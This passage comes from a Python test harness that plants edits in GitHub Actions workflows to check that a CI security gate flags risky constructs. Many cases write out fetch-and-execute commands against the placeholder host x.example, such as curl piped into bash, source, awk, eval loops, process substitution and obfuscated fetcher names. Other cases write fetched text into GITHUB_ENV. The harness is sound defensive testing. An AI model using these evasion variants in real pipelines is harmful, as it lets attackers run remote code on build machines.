    # 8b: `container pull` (the fourth review's P01). docker 29.7 has no such
    # subcommand, but the gate reads it as a pull, so an alias cannot slip by.
    (R, "M55 docker container pull by tag (round 5)",
     add(ZZ, wf("      - run: docker container pull ocaml/opam:latest\n")),
     r"FLOATING-IMAGE: .*`docker container pull ocaml/opam:latest`"),
    (A, "M56 docker container pull by digest (round 5)",
     add(ZZ, wf(f"      - run: docker container pull ocaml/opam@sha256:{D64}\n")),
     None),
    # 9a: bubblewrap back in the base package set (C-203 removed it).
    (R, "M57 composite: bubblewrap re-added to the base apt install (C-203)",
     sub(COMPOSITE, ("        sudo apt-get install -y \\\n          $multilib \\\n",
                     "        sudo apt-get install -y \\\n          bubblewrap \\\n          $multilib \\\n")),
     r"COMPOSITE-NOT-CANONICAL: .*step 1 `Install system packages \(Linux\)` differs .* in \['run'\]"),

    # ── round 6: the re-check of 0f93a190 (NEW-1..NEW-8; C-202 amended) ──
    # NEW-1: `source` / `.` of a stdin path after a fetcher.
    (R, "Q01 curl | source /dev/stdin (round 6, NEW-1)",
     add(ZZ, wf(blk(f"{FETCH} | source /dev/stdin"))),
     r"FETCH-EXEC: .*pipes fetched text into `source`, which runs it as a program"),
    (R, "Q02 curl | . /dev/fd/0 and | . - (round 6, NEW-1)",
     add(ZZ, wf(blk(f"{FETCH} | . /dev/fd/0") + blk(f"{FETCH} | . -"))),
     (r"`curl -fsSL https://x\.example/i \| \. /dev/fd/0` pipes fetched text into `\.`, which runs it as a program",
      r"`curl -fsSL https://x\.example/i \| \. -` pipes fetched text into `\.`, which runs it as a program")),
    (R, "Q03 a stdin path through /proc/<p>/root, /proc/self/task/<t>/fd/0, a leading .. (round 6, NEW-1)",
     add(ZZ, wf(blk(f"{FETCH} | bash /proc/self/root/dev/stdin")
                + blk(f"{FETCH} | python3 /proc/1/root/proc/self/fd/0")
                + blk(f"{FETCH} | sh /proc/self/task/1/fd/0")
                + blk(f"{FETCH} | bash ../../../../../../../dev/stdin"))),
     (r"`[^`]*\| bash /proc/self/root/dev/stdin` pipes fetched text into `bash`, which runs it as a program",
      r"`[^`]*\| python3 /proc/1/root/proc/self/fd/0` pipes fetched text into `python3`, which runs it as a program",
      r"`[^`]*\| sh /proc/self/task/1/fd/0` pipes fetched text into `sh`, which runs it as a program",
      r"`[^`]*\| bash \.\./\.\./\.\./\.\./\.\./\.\./\.\./dev/stdin` pipes fetched text into `bash`, which runs it as a program")),
    # NEW-6: other ways to run a fetched program.
    (R, "Q04 a stdin path held in a variable: D=/dev/stdin; curl | bash \"$D\" (round 6, NEW-6)",
     add(ZZ, wf(blk("D=/dev/stdin", f"{FETCH} | bash \"$D\""))),
     r"`[^`]*\| bash \"\$D\"` pipes fetched text into `bash`, which runs it as a program"),
    (R, "Q05 curl > >(bash) and exec > >(bash) (round 6, NEW-6)",
     add(ZZ, wf(blk(f"{FETCH} > >(bash)") + blk("exec > >(bash)", FETCH))),
     (r"`curl -fsSL https://x\.example/i > >\(bash\)`: the process substitution `>\(bash \.\.\.\)` in a run block that fetches",
      r"`exec > >\(bash\)`: the process substitution `>\(bash \.\.\.\)`")),
    (R, "Q06 curl | tee >(bash), curl | cat <(bash) (round 6, NEW-6)",
     add(ZZ, wf(blk(f"{FETCH} | tee >(bash)") + blk(f"{FETCH} | cat <(sh)"))),
     (r"`[^`]*\| tee >\(bash\)`: the process substitution `>\(bash \.\.\.\)`",
      r"`[^`]*\| cat <\(sh\)`: the process substitution `<\(sh \.\.\.\)`")),
    (R, "Q07 curl | xargs -0 bash -c; curl | xargs grep (round 6, NEW-6)",
     add(ZZ, wf(blk(f"{FETCH} | xargs -0 bash -c") + blk(f"{FETCH} | xargs grep x"))),
     (r"`[^`]*\| xargs -0 bash -c` pipes fetched text into `bash`, which is not in FETCH_CONSUMERS",
      r"`[^`]*\| xargs grep x` pipes fetched text into `grep` under xargs")),
    (R, "Q08 curl | sh -c \"$(cat)\"; curl | cat \"$(bash)\" (round 6, NEW-6)",
     add(ZZ, wf(blk(f"{FETCH} | sh -c \"$(cat)\"") + blk(f"{FETCH} | cat \"$(bash)\""))),
     (r"`[^`]*\| sh -c \"\$\(cat\)\"` pipes fetched text into `sh`, which is not in FETCH_CONSUMERS",
      r"`[^`]*\| cat \"\$\(bash\)\"` pipes fetched text into `cat` with a command-substitution operand")),
    (R, "Q09 curl | awk -f /dev/stdin (round 6, NEW-6)",
     add(ZZ, wf(blk(f"{FETCH} | awk -f /dev/stdin"))),
     r"pipes fetched text into `awk`, which runs it as a program"),
    (R, "Q10 the allow-list: perl -e, sed e, sort --compress-program, while read, parallel, jq | bash (round 6)",
     add(ZZ, wf(blk(f"{FETCH} | perl -e 'eval join \"\", <STDIN>'") + blk(f"{FETCH} | sed e")
                + blk(f"{FETCH} | sort --compress-program=sh")
                + blk(f"{FETCH} | while read -r l; do eval \"$l\"; done")
                + blk(f"{FETCH} | parallel") + blk(f"{FETCH} | jq -r .x | bash"))),
     (r"pipes fetched text into `perl`, which is not in FETCH_CONSUMERS",
      r"pipes fetched text into `sed`, which is not in FETCH_CONSUMERS",
      r"pipes fetched text into `sort`, which is not in FETCH_CONSUMERS",
      r"pipes fetched text into `read`, which is not in FETCH_CONSUMERS",
      r"pipes fetched text into `parallel`, which is not in FETCH_CONSUMERS",
      r"`[^`]*\| jq -r \.x \| bash` pipes fetched text into `bash`, which runs it as a program")),
    (R, "Q11 a pipe continued on the next line: `curl ... |` NEWLINE `bash` (round 6)",
     add(ZZ, wf(blk(f"{FETCH} |", "  bash"))),
     r"`curl -fsSL https://x\.example/i \| bash` pipes fetched text into `bash`, which runs it as a program"),
    (R, "Q12 a group, subshell or loop carrying a fetcher into a pipe (round 6)",
     add(ZZ, wf(blk("{", f"  {FETCH}", "} | bash") + blk(f"( {FETCH} ) | bash")
                + blk("for u in a; do", f"  {FETCH}", "done | sh"))),
     (r"`\} \| bash` pipes fetched text \(from `\}`, which in a run block that fetches",
      r"`\( curl [^`]*\) \| bash` pipes fetched text \(from `\)`",
      r"`done \| sh` pipes fetched text \(from `done`")),
    (R, "Q13 a function the block defines, piped (round 6)",
     add(ZZ, wf(blk(f"f() {{ {FETCH}; }}", "f | bash"))),
     r"`f \| bash` pipes fetched text \(from `f`, which in a run block that fetches"),
    (R, "Q14 reserved words before the fetcher: if, !, { (round 6)",
     add(ZZ, wf(blk(f"if {FETCH} | bash; then :; fi") + blk(f"! {FETCH} | bash")
                + blk(f"{{ {FETCH} | bash; }}"))),
     (r"`if curl [^`]*\| bash; then :; fi` pipes fetched text into `bash`",
      r"`! curl [^`]*\| bash` pipes fetched text into `bash`",
      r"`\{ curl [^`]*\| bash; \}` pipes fetched text into `bash`")),
    (R, "Q15 a fetcher named by a variable, or a command word the gate cannot resolve (round 6)",
     add(ZZ, wf(blk("F=curl", "$F -fsSL https://x.example/i | bash") + blk("$CMD x | bash")
                + blk("$'\\x63url' -fsSL https://x.example/i | sh"))),
     (r"`\$F -fsSL [^`]*\| bash` pipes fetched text into `bash`, which runs it as a program",
      r"`\$CMD x \| bash` pipes fetched text \(from `\$CMD`, a command word this gate cannot resolve",
      r"pipes fetched text \(from `\$\\x63url`, a command word this gate cannot resolve")),
    (R, "Q16 curl/wget inside $(...), backticks, <(...), a here-string, across lines (round 6)",
     add(ZZ, wf(blk("X=$(curl -fsSL https://x.example/a)") + blk("Y=$(", "  wget -qO- https://x.example/b", ")")
                + blk("Z=`curl -fsSL https://x.example/c`") + blk("bash <<< \"$(curl -fsSL https://x.example/d)\"")
                + blk("diff <(curl -fsSL https://x.example/e) /tmp/x"))),
     (r"`\$\(curl -fsSL https://x\.example/a\)` puts curl/wget inside a command or process substitution",
      r"`\$\( wget -qO- https://x\.example/b \)` puts curl/wget inside",
      r"``curl -fsSL https://x\.example/c`` puts curl/wget inside",
      r"`\$\(curl -fsSL https://x\.example/d\)` puts curl/wget inside",
      r"`<\(curl -fsSL https://x\.example/e\)` puts curl/wget inside")),
    (R, "Q17 a program read from stdin in a block that fetches: echo '...' | sh, bash <<< '...' (round 6)",
     add(ZZ, wf(blk(f"echo '{FETCH} | sh' | sh") + blk(f"bash <<< '{FETCH} | sh'"))),
     (r"`echo '[^`]*' \| sh`: `sh` reads its program from stdin in a run block that fetches",
      r"`bash <<< '[^`]*'`: `bash` reads its program from stdin in a run block that fetches")),
    (R, "Q18 sh -c / eval of an expansion in a block that fetches (round 6)",
     add(ZZ, wf(blk(f"X='{FETCH} | sh'", "bash -c \"$X\"")
                + blk("curl -fsS -o /tmp/x https://x.example/i", "bash -c \"$PROG\"", "eval \"$PROG2\""))),
     (r"`curl -fsSL https://x\.example/i \| sh` pipes fetched text into `sh`, which runs it as a program",
      r"`bash -c \"\$PROG\"`: `bash` runs a program built from `\$PROG`, which this gate cannot resolve",
      r"`eval \"\$PROG2\"`: `eval` runs a program built from `\$PROG2`")),
    (R, "Q19 coproc, mkfifo and expand_aliases in a block that fetches; a split-quoted fetcher (round 6)",
     add(ZZ, wf(blk("coproc bash", "curl -fsSL https://x.example/i >&\"${COPROC[1]}\"")
                + blk("mkfifo /tmp/p", FETCH)
                + blk("shopt -s expand_aliases", FETCH)
                + blk("exec > >(bash)", "\"cu\"\"rl\" -fsSL https://x.example/i"))),
     (r"`coproc bash` makes a coprocess in a run block that fetches",
      r"`mkfifo /tmp/p` makes a FIFO in a run block that fetches",
      r"`shopt -s expand_aliases` makes an alias",
      r"`exec > >\(bash\)`: the process substitution")),
    (R, "Q20 fetched text written to GITHUB_ENV, GITHUB_PATH, by tee or by a group (round 6)",
     add(ZZ, wf(blk(f"{FETCH} >> \"$GITHUB_ENV\"") + blk("curl -fsSL -o \"$GITHUB_PATH\" https://x.example/i")
                + blk(f"{FETCH} | tee -a \"$GITHUB_ENV\"") + blk("{", f"  {FETCH}", "} >> \"$BASH_ENV\""))),
     (r"`curl [^`]*>> \"\$GITHUB_ENV\"` writes fetched text to a GITHUB_\* file",
      r"`curl -fsSL -o \"\$GITHUB_PATH\" [^`]*` writes fetched text to a GITHUB_\* file",
      r"`[^`]*\| tee -a \"\$GITHUB_ENV\"` writes fetched text to a GITHUB_\* file",
      r"`\} >> \"\$BASH_ENV\"` redirects a group's output to a GITHUB_\* file or BASH_ENV")),
    (A, "Q21 what fetched text may reach: FETCH_CONSUMERS, a file, the log (round 6)",
     add(ZZ, wf(blk(f"{FETCH} | jq .") + blk(f"{FETCH} | jq -r .x | head -1")
                + blk(f"{FETCH} | tee /tmp/out | grep -q ok") + blk(f"{FETCH} | sha256sum")
                + blk(f"{FETCH} | tee >(sha256sum) > /tmp/x") + blk("curl -fsSL -o /tmp/x https://x.example/i")
                + blk("curl -fsS https://x.example/health || true"))),
     None),
    (A, "Q22 a block that fetches keeps its other pipelines, substitutions and scripts (round 6)",
     add(ZZ, wf(blk("S=$(sed -n '1,2p' f | sed 's/a/b/')", "T=$(date +%s)",
                    "curl -fsS -X POST --data \"$S $T\" https://x.example/hook || true",
                    "bash ./scripts/notify.sh", "python3 -c 'print(1)'"))),
     None),
    (A, "Q23 with no fetcher: interpreters on stdin, here-docs, groups to GITHUB_ENV, sh -c with $VAR (round 6)",
     add(ZZ, wf(blk("echo '{}' | python3 -c 'import json,sys; json.load(sys.stdin)'")
                + blk("bash /dev/stdin <<'EOF'", "echo hi", "EOF") + blk("( echo a ) | sort")
                + blk("for x in a b; do echo $x; done | python3 -c 'import sys; print(sys.stdin.read())'")
                + blk("{", "  echo A=1", "} >> \"$GITHUB_ENV\"") + blk("bash -c \"echo $HOME\"")
                + blk("IFS=$'\\n' read -r a <<< \"x\""))),
     None),
    # The pipeline reader: a process substitution after a redirection, and
    # reserved words before a command word (both hid commands from 9d).
    (R, "Q24 > >(apt-get install opam) and `then cp ... opam` (round 6)",
     add(ZZ, wf(blk("echo x > >(apt-get install -y opam)")
                + blk("if true; then cp /tmp/x /usr/local/bin/opam; fi"))),
     (r"a `apt-get` command names opam",
      r"writes a file named opam with `cp`: `if true; then cp /tmp/x /usr/local/bin/opam; fi`")),
    # NEW-7: a templated or non-string job name; triggers and job shapes of a
    # required context's workflow.
    (R, "Q25 TEMPLATED-JOB-NAME: ${{ 'unit-tests' }} in a dispatchable workflow; a non-string name (round 6, NEW-7)",
     add(ZZ, "name: planted\non: workflow_dispatch\njobs:\n  foo:\n    name: ${{ 'unit-tests' }}\n"
             "    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"
             "  bar:\n    name: [a]\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"),
     (r"TEMPLATED-JOB-NAME: \.github/workflows/zz\.yml job `foo` has `name: \"\$\{\{ 'unit-tests' \}\}\"`, an expression",
      r"TEMPLATED-JOB-NAME: \.github/workflows/zz\.yml job `bar` has `name: \['a'\]`, not a string")),
    (R, "Q26 REQUIRED-TRIGGER: repository_dispatch, workflow_run, schedule on required workflows (round 6, NEW-7)",
     multi(sub(UNIT, ("  pull_request:\n", "  repository_dispatch:\n  pull_request:\n")),
           sub(".github/workflows/l1-smoke.yml", ("  pull_request:\n", "  schedule:\n    - cron: '0 3 * * *'\n  pull_request:\n")),
           sub(".github/workflows/perf-ci.yml", ("  pull_request:\n", "  workflow_run:\n    workflows: [x]\n  pull_request:\n"))),
     (r"REQUIRED-TRIGGER: required context 'unit-tests' is published by \.github/workflows/unit-tests\.yml, which has a `repository_dispatch:` trigger",
      r"REQUIRED-TRIGGER: required context 'l1-smoke' .*`schedule:` trigger",
      r"REQUIRED-TRIGGER: required context 'perf-ci' .*`workflow_run:` trigger")),
    (R, "Q27 REQUIRED-TRIGGER: an `on:` block that cannot be read (round 6)",
     add(ZZ, "name: planted\non: 5\njobs:\n  perf-ci:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: echo\n"),
     r"REQUIRED-TRIGGER: required context 'perf-ci' is published by \.github/workflows/zz\.yml, whose `on:` block is not a string"),
    (R, "Q28 REQUIRED-JOB-SHAPE: a required job with a matrix; one that is a reusable-workflow call (round 6)",
     multi(sub(UNIT, ("    runs-on: ubuntu-24.04\n", "    runs-on: ubuntu-24.04\n    strategy:\n      matrix:\n        k: [a]\n")),
           add(ZZ, "name: planted\non: pull_request\njobs:\n  xxh-selfcheck:\n    uses: ./.github/workflows/unit-tests.yml\n")),
     (r"REQUIRED-JOB-SHAPE: required context 'unit-tests' is job `unit-tests` of \.github/workflows/unit-tests\.yml, which is a matrix job",
      r"REQUIRED-JOB-SHAPE: required context 'xxh-selfcheck' is job `xxh-selfcheck` of \.github/workflows/zz\.yml, which is a reusable-workflow call")),
    (A, "Q29 a workflow that publishes no required context may have any trigger, a matrix, a literal name (round 6)",
     add(ZZ, "name: planted\non:\n  repository_dispatch:\n  schedule:\n    - cron: '0 3 * * *'\n  workflow_dispatch:\n"
             "jobs:\n  foo:\n    name: Some literal name\n    runs-on: ${{ matrix.os }}\n    strategy:\n      matrix:\n"
             "        os: [ubuntu-24.04]\n    steps:\n      - run: echo\n"),
     None),
    # NEW-3: images GitHub has retired.
    (R, "Q30 RETIRED-RUNNER: ubuntu-20.04, windows-2019, macos-12, macos-13-xlarge, ubuntu-18.04 by matrix (round 6, NEW-3)",
     multi(add(ZZ, "name: planted\non: workflow_dispatch\njobs:\n"
                   "  a:\n    runs-on: ubuntu-20.04\n    steps:\n      - run: echo\n"
                   "  b:\n    runs-on: windows-2019\n    steps:\n      - run: echo\n"
                   "  c:\n    runs-on: macos-12\n    steps:\n      - run: echo\n"
                   "  d:\n    runs-on: macos-13-xlarge\n    steps:\n      - run: echo\n"
                   "  e:\n    runs-on: ${{ matrix.os }}\n    strategy:\n      matrix:\n        os: [ubuntu-24.04, Ubuntu-18.04]\n"
                   "    steps:\n      - run: echo\n")),
     (r"RETIRED-RUNNER: \.github/workflows/zz\.yml job 'a' runs on `ubuntu-20\.04`, an image GitHub has retired \(actions/runner-images#11101",
      r"RETIRED-RUNNER: .*job 'b' runs on `windows-2019`.*#12045",
      r"RETIRED-RUNNER: .*job 'c' runs on `macos-12`.*#10721",
      r"RETIRED-RUNNER: .*job 'd' runs on `macos-13-xlarge`.*#13046",
      r"RETIRED-RUNNER: .*job 'e' runs on `Ubuntu-18\.04`.*#6002")),
    (A, "Q31 supported images: ubuntu-24.04-arm, macos-14, macos-15-intel, windows-2022, windows-2025 (round 6)",
     add(ZZ, "name: planted\non: workflow_dispatch\njobs:\n"
             "  a:\n    runs-on: ${{ matrix.os }}\n    strategy:\n      matrix:\n"
             "        os: [ubuntu-24.04-arm, macos-14, macos-15-intel, windows-2022, windows-2025]\n"
             "    steps:\n      - run: echo\n"),
     None),
    # NEW-8: an actions/cache SHA needs an exact vX.Y.Z label.
    (R, "Q32 LEGACY-CACHE: actions/cache registered as a bare `v3`, and as `v4.2` (round 6, NEW-8)",
     multi(reg("actions/cache", CACHE_V3_0, "v3"), reg("actions/cache", CACHE_V4_1, "v4.2"),
           add(ZZ, wf(f"      - uses: actions/cache@{CACHE_V3_0} # v3\n        with:\n          path: x\n          key: k\n"
                      f"      - uses: actions/cache@{CACHE_V4_1} # v4.2\n        with:\n          path: y\n          key: k\n"))),
     (r"LEGACY-CACHE: .*`actions/cache@4{40} # v3` \(line \d+\), whose registry label is not an exact vX\.Y\.Z",
      r"LEGACY-CACHE: .*`actions/cache@5{40} # v4\.2` \(line \d+\), whose registry label is not an exact vX\.Y\.Z")),
    (A, "Q33 actions/cache v3.4.0, the v3 floor itself (round 6)",
     multi(reg("actions/cache", CACHE_V3_0, "v3.4.0"),
           add(ZZ, wf(f"      - uses: actions/cache@{CACHE_V3_0} # v3.4.0\n        with:\n          path: x\n          key: k\n"))),
     None),
    # NEW-2: refusal branches the re-check found without a case.
    (R, "Q34 an action file that is not UTF-8 (latin-1) (round 6, NEW-2)",
     add(".github/actions/x/action.yml",
         "name: caf\xe9\nruns:\n  using: composite\n  steps:\n    - name: s\n      shell: bash\n      run: echo\n".encode("latin-1")),
     r"UNREADABLE-ACTION: \.github/actions/x/action\.yml is not valid UTF-8 YAML"),
    (R, "Q35 an action file that is not valid YAML (round 6, NEW-2)",
     add(".github/actions/y/action.yml", "name: y\nruns: [\n  using: composite\n"),
     r"UNREADABLE-ACTION: \.github/actions/y/action\.yml is not valid UTF-8 YAML"),
    (R, "Q36 a redirection that writes a file named opam (round 6, NEW-2)",
     add(ZZ, wf(blk("cat /tmp/x > /usr/local/bin/opam") + blk("cat /tmp/y >> ./opam"))),
     (r"OPAM-ELSEWHERE: .* writes a file named opam: `cat /tmp/x > /usr/local/bin/opam`",
      r"OPAM-ELSEWHERE: .* writes a file named opam: `cat /tmp/y >> \./opam`")),
    (R, "Q37 opam via rpm, cave, tdnf and pkcon (round 6, NEW-2)",
     add(ZZ, wf(blk("sudo rpm -ivh ./opam-2.1.0-1.x86_64.rpm") + blk("sudo cave resolve -x opam")
                + blk("sudo tdnf install -y opam") + blk("pkcon install -y opam"))),
     (r"a `rpm` command names opam", r"a `cave` command names opam",
      r"a `tdnf` command names opam", r"a `pkcon` command names opam")),
]


def apply_edit(root: Path, edit) -> str | None:
    """Apply one planted edit; return a ROT message if an anchor is missing."""
    kind, name, payload = edit
    if kind == "multi":
        for e in payload:
            err = apply_edit(root, e)
            if err:
                return err
        return None
    if kind == "add":
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        # bytes as given (M21); text with no newline translation (M19, M20)
        data = payload if isinstance(payload, bytes) else payload.encode("utf-8")
        (root / name).write_bytes(data)
        return None
    if kind == "link":
        os.symlink(payload, root / name)
        return None
    if kind == "del":
        if not (root / name).is_file():
            return f"{name} does not exist"
        (root / name).unlink()
        return None
    if kind == "reg":
        f = root / REGISTRY
        d = json.loads(f.read_text())
        sha, ver = payload
        d.setdefault(name, {})[sha] = ver
        f.write_text(json.dumps(d, indent=2) + "\n")
        return None
    f = root / name
    t = f.read_text()
    for old, new in payload:
        if t.count(old) != 1:
            return f"anchor occurs {t.count(old)} times in {name}"
        t = t.replace(old, new)
    f.write_text(t)
    return None


def load_gate(gate: Path):
    spec = importlib.util.spec_from_file_location(f"_wt_gate_{abs(hash(str(gate)))}", gate)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def make_runner(gate: Path, force_subprocess: bool):
    mod = None
    if not force_subprocess:
        # A gate that cannot even be imported fails here, loudly; an older
        # gate whose main() takes no argv is run as a subprocess instead.
        mod = load_gate(gate)
        if not inspect.signature(mod.main).parameters:
            mod = None

    if mod is None:
        def run(root: Path) -> tuple[int, str]:
            p = subprocess.run([sys.executable, str(gate), "--repo", str(root)],
                               capture_output=True, text=True)
            return p.returncode, p.stdout + p.stderr
        return run, "subprocess"

    def run(root: Path) -> tuple[int, str]:
        # A gate that CRASHES is not caught: the traceback ends the whole
        # run with a non-zero exit, which is the honest outcome.
        buf = io.StringIO()
        try:
            with contextlib.redirect_stdout(buf), contextlib.redirect_stderr(buf):
                rc = mod.main(["--repo", str(root)])
        except SystemExit as exc:   # argparse errors exit 2
            rc = exc.code if isinstance(exc.code, int) else 2
        return rc, buf.getvalue()
    return run, "in-process"


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--gate", default=str(REPO / "scripts/tools/check_workflow_triggers.py"))
    ap.add_argument("--subprocess", action="store_true",
                    help="run the gate as a subprocess even if it can run in-process")
    ns = ap.parse_args()
    gate = Path(ns.gate).resolve()
    run_gate, how = make_runner(gate, ns.subprocess)
    bad = 0
    print(f"[wt-killtests] gate {gate} ({how}); {len(CASES)} case(s)")
    with tempfile.TemporaryDirectory() as td:
        base = Path(td) / "base"
        shutil.copytree(REPO / ".github", base / ".github", symlinks=True)
        rc, out = run_gate(base)
        if rc != 0:
            print(f"[wt-killtests] FAIL: the unmutated tree does not PASS (rc={rc}); "
                  f"every result below would be vacuous\n{out}")
            return 1
        for i, (want, label, edit, rx) in enumerate(CASES):
            root = Path(td) / f"c{i}"
            shutil.copytree(base, root, symlinks=True)
            err = apply_edit(root, edit)
            if err:
                print(f"[wt-killtests] ROT: case '{label}': {err}")
                bad += 1
                continue
            rc, out = run_gate(root)
            if want == R:
                rxs = (rx,) if isinstance(rx, str) else rx
                missing = [x for x in rxs if re.search(x, out, re.S) is None]
                ok = rc == 1 and not missing
            else:
                missing = []
                ok = rc == 0
            print(f"[wt-killtests] {'ok  ' if ok else 'FAIL'} {want} {label} (rc={rc})")
            if not ok:
                bad += 1
                for x in missing:
                    print(f"    missing finding: {x}")
                print("    " + out.strip().replace("\n", "\n    ")[:2000])
            shutil.rmtree(root, ignore_errors=True)
    n = len(CASES)
    if bad:
        print(f"[wt-killtests] FAIL: {bad} of {n} case(s) had the wrong outcome")
        return 1
    print(f"[wt-killtests] PASS: {n} case(s) "
          f"({sum(c[0] == R for c in CASES)} refused, {sum(c[0] == A for c in CASES)} "
          f"accepted) against a clean tree that passes")
    return 0


if __name__ == "__main__":
    sys.exit(main())
